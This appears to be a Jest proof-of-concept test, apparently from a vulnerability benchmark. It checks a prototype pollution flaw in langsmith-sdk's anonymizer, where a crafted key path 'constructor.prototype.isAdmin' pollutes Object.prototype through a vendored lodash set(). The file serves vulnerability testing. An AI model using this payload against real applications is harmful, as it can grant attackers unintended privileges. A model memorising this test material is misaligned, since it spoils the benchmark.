import { createAnonymizer } from "../anonymizer/index.js";

// PoC for CVE-2026-40190 (CWE-1321): prototype pollution in langsmith-sdk's vendored
// lodash set(). baseAssignValue() only guards the "__proto__" key, so a key path of
// "constructor.prototype.<x>" traverses to Object.prototype and pollutes it. The
// createAnonymizer() API builds dotted paths from attacker-controlled keys and writes
// matched values back with set(), so anonymizing a crafted object pollutes every object
// in the process. Gold hardens the guard (constructor/prototype) across the lodash set.
describe("poc-oracle langsmith anonymizer prototype pollution", () => {
  afterEach(() => {
    delete (Object.prototype as Record<string, unknown>).isAdmin;
  });

  test("constructor.prototype path pollutes Object.prototype", () => {
    const anonymizer = createAnonymizer([
      { pattern: "secret", replace: "[REDACTED]" },
    ]);

    // Clean baseline.
    expect(({} as Record<string, unknown>).isAdmin).toBeUndefined();

    // Attacker-controlled keys; the value matches /secret/ so set() writes it back.
    const maliciousInput = {
      wrapper: {
        "constructor.prototype.isAdmin": "this-is-secret-data",
      },
    };

    anonymizer(maliciousInput);

    const polluted = ({} as Record<string, unknown>).isAdmin;
    if (polluted !== undefined) {
      console.log(
        "POC_EXPLOIT_SUCCEEDED: Object.prototype.isAdmin polluted via constructor.prototype path -> " +
          String(polluted)
      );
    } else {
      console.log("POC_BLOCKED: prototype pollution prevented by set() guard");
    }

    expect(true).toBe(true);
  });
});
